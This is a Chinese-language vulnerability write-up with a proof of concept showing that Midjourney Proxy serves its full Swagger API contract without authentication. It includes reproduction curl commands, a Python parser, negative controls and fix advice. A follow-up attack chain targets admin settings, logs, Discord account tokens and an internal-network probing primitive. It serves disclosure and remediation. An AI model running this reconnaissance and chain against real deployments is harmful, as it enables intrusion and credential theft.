# Midjourney Proxy Swagger 契约零鉴权泄露（v12.1.7 / v12.2.2 双实例实测）

## 一句话
Swagger 文档面落在 admin 鉴权中间件管辖链之外，零凭据取走完整 OpenAPI 3.0.1 契约：
**121 条路径 / 126 个操作**，其中 **38 条 `/mj/admin/*` 路径展开为 43 个操作方法**，
并显式标注 `Authorization` 头承载 apiKey。泄露的是**契约不是数据**（管理接口本体仍 401）。
性质是**同一守卫内的路径级白名单漏配**，不是全站无鉴权 —— 这一点必须用阴性对照坐实。

## 前置条件
- 目标为 Midjourney Proxy（ASP.NET Core / Kestrel；容器化部署常见 bridge 网段 172.23.0.0/16）
- 8086 / 8004 / 7860 等端口公网可达
- 无需账号 / Cookie / Authorization 头
- curl 必须 `--noproxy '*'` 直连（走 mitm 代理会 502 或改写 content-length → 假阴性）
- 全程只读 GET，串行 ≥1.2s

## 复现（原样可跑）

### ① 取规范本体（主判据）
```bash
curl -s --noproxy '*' -D - -o swagger.json \
  http://<IP>:<PORT>/swagger/v1/swagger.json
```
预期回显：
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Server: Kestrel
Content-Length: 306691        # v12.2.2 实测；v12.1.7 实测 304743，同为 300KB 量级
```

### ② 结构化判读
```bash
python3 - <<'EOF'
import json
d = json.load(open('swagger.json'))
p = d['paths']
print("openapi:", d.get('openapi'))                       # 3.0.1
print("info:", d.get('info'))                              # {"title":"Midjourney API","version":"v1"}
print("schemes:", json.dumps(d['components']['securitySchemes'], ensure_ascii=False))
print("global security:", json.dumps(d.get('security')))
print("paths:", len(p), "operations:", sum(len(v) for v in p.values()))
adm = [x for x in p if x.startswith('/mj/admin')]
print("admin paths:", len(adm), "admin ops:", sum(len(p[x]) for x in adm))
# 逐 operation 找显式 security:[]（真正免鉴权的方法）
noauth = [(m.upper(), path) for path, v in p.items() for m, o in v.items()
          if isinstance(o, dict) and o.get('security') == []]
print("ops with security==[]:", len(noauth))
for x in sorted(adm): print("  ", ",".join(m.upper() for m in p[x]), x)
EOF
```
实测输出（口径以本条为准）：
```
openapi: 3.0.1
info: {'title': 'Midjourney API', 'version': 'v1'}
schemes: {"ApiKey": {"type": "apiKey", "description": "在下框中输入请求头中需要添加的授权 Authorization: {Token}", "name": "Authorization", "in": "header"}}
global security: [{"ApiKey": []}]
paths: 121 operations: 126
admin paths: 38 admin ops: 43
ops with security==[]: 0
```
> 注：任务摘要里写的「45 条」与实测口径不一致，按 paths 去重为 38 条、按 method 展开为 43 个操作。复现时以脚本计数为准，不要引用 45。

### ③ 人读 UI + 阴性对照（缺这一步就会把「全站无鉴权」误报成本漏洞）
```bash
# 人读 UI 匿名可达，指向 v1/swagger.json
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
  http://<IP>:<PORT>/swagger/index.html
# 200 4747

# ★ 同守卫阴性对照：这些路径都被拦 ⇒ 证明是 /swagger/v1/ 白名单漏配
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" http://<IP>:<PORT>/swagger.json
# 401 29   「Authorization header missing.」
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" http://<IP>:<PORT>/openapi.json
# 401 29   「Authorization header missing.」
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" http://<IP>:<PORT>/umi.05435a24.js.map
# 401 29   「Authorization header missing.」
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" http://<IP>:<PORT>/preload_helper.7436a820.js.map
# 401 29   「Authorization header missing.」

# 数据面边界：契约泄露 ≠ 业务面可达
curl -s --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" http://<IP>:<PORT>/mj/admin/setting
# 401 15   「账号无权限」
```

## 泄露内容（判读要点）
- `securitySchemes` 明确「只需一个 `Authorization` 头承载 token」，与 `/mj/admin/login` 返回的 apiSecret 直接对接 —— 拿到 token 后所有请求模板立即可用，不用再猜参数。
- 38 条 `/mj/admin/*` 路径中的高价值收口点：

| 方法 | 路径 | 价值 |
|---|---|---|
| GET/POST | /mj/admin/setting | 读/写全量系统配置（SMTP 口令、Discord 账号池、第三方 key） |
| GET | /mj/admin/download-logs | 下载运行日志（历史常含 token 与 SQL） |
| GET | /mj/admin/probe | 读日志 tail |
| POST | /mj/admin/restart | 重启服务（可用性影响） |
| POST | /mj/admin/validate-database-connection | 服务端主动连库校验（可作 server-side request validation / 内网探测原语） |
| POST | /mj/admin/load-consul-setting | 从 Consul 拉配置 |
| GET/POST | /mj/admin/accounts、/mj/admin/account/{id} | Discord 账号池（含 UserToken）读写 |
| POST | /mj/admin/account-import/youchuan | 批量导入账号（写） |
| GET | /mj/admin/current | 当前登录者身份回显 |
| POST | /mj/admin/login、/mj/admin/register、/mj/admin/logout | 身份入口 |
| GET | /mj/home、/Health | 匿名运行态（见同库 `midjourney-proxy-mj-home-unauth-runtime-env-leak`，#28779） |

- 另含完整路径参数名、请求体模型、HTTP 方法 —— 等价于免凭据强度验证的接口测绘，比从前端 bundle 逆向拼路由更完整准确。

## 成因（源码对齐）
上游 `trueai-org/midjourney-proxy` tag **v12.1.7**（commit 95a6022）：
- `src/Midjourney.API/SimpleAuthMiddleware.cs:44-49` 仅对 `/health`、`/debug` 前缀直接放行，`/swagger` 未纳入中间件管辖链 → Swagger 由静态文件 / 独立管线直出，不受 admin 鉴权约束。
- 但同批实测 `/swagger.json`、`/openapi.json`、`/umi.*.js.map` 均 401/29B ⇒ 守卫覆盖范围与静态文件路由的前缀匹配存在缝隙，`/swagger/v1/` 恰落在白名单侧。
- `HomeController.cs:36-39` 为 `[AllowAnonymous]` 类级标注，说明 `/mj/home` 字段过量属上游设计问题（同库 #28779）。

## 判据与边界
- **成立**：`/swagger/v1/swagger.json` → 200 + JSON 且 `openapi`/`paths` 可解析；**同时** `/swagger.json`、`/openapi.json`、`/mj/admin/*` 均 → 401。
- **假阳性排除**：
  - 所有路径都 200 且字节数相同 = 前端 catch-all 兜底页；
  - 返回 HTML 首页而非 JSON = 同上；
  - 200 但 `paths` 为 0 = 文档被裁剪/关闭；
  - 若 `/swagger.json` 也 200 ⇒ 是全站无鉴权（影响面更大），标题与严重度要改写。
- **影响边界**：不直接回吐业务数据。`/mj/admin/setting` 无 token 仍 401/15B「账号无权限」，需另配身份腿（弱凭据验证登录 / 数据库 admin 表 / 配置文件）才能落到数据面。

## 组合打法
1. 本条拿全量接口清单与鉴权契约；
2. 同宿主 `/mj/home`（#28779）拿版本、内网 IP `172.23.0.2`、hostname、`/app`；
3. `/health` 拿 machineName / processId 确认容器形态（同批实测 `{"status":"Healthy","machineName":"25203ed9fbf2","processId":1}`，放行逻辑硬编码在 `SimpleAuthMiddleware.cs:44`）；
4. 拿到 admin token 后按清单只读优先：`setting` → `download-logs` → `accounts`，再评估 `restart` / `load-consul-setting` / `validate-database-connection`（后者可当内网探测原语）。

## 修复建议
1. Swagger 仅在 `ASPNETCORE_ENVIRONMENT=Development` 时注册 `UseSwagger()/UseSwaggerUI()`，或加 `EnableSwagger=false`；
2. 若生产必须保留，把 `/swagger` 纳入 `SimpleAuthMiddleware` 鉴权链（而不是只拦 `/swagger.json` 兄弟路径）；
3. 同步收敛 `/mj/home` 的字段过量问题。

## 配套脚本
`poc.sh`（同目录）把上述四步串成一条：栈指纹 → 契约解析（含 admin 子集与 hot 路径高亮）→ 阴性对照 → 伴生匿名面。

```bash
bash poc.sh http://<IP>:<PORT>
```